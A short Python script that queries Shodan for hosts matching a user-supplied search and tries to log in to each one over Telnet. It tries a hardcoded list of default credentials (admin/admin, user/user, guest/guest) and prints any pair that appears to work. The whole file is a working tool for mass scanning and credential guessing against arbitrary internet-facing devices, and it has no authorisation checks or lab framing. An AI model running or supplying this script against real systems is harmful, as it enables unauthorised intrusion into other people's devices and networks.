import shodan
import telnetlib

api = shodan.Shodan("your_shodan_api_key")


DEFAULT_CREDENTIALS = [
    ("admin", "admin"),
    ("user", "user"),
    ("guest", "guest"),
]


def test_telnet_access(host, port=23, timeout=5):
    for username, password in DEFAULT_CREDENTIALS:
        try:
            with telnetlib.Telnet(host, port, timeout) as tn:
                tn.read_until(b"login:", timeout)
                tn.write(username.encode() + b"\n")

                tn.read_until(b"password:", timeout)
                tn.write(password.encode() + b"\n")

                response = tn.read_until(b"$", timeout)

                if b"incorrect" not in response.lower() and b"failed" not in response.lower():
                    print(f"Possible successful login: {username}:{password}")
                    return True

        except Exception as e:
            print(f"Connection/error for {username}: {e}")

    return False


query = input("Enter your Shodan query: ")
results = api.search_cursor(query)
for result in results:
    ip = result.get("ip_str")
    test_telnet_access(ip)
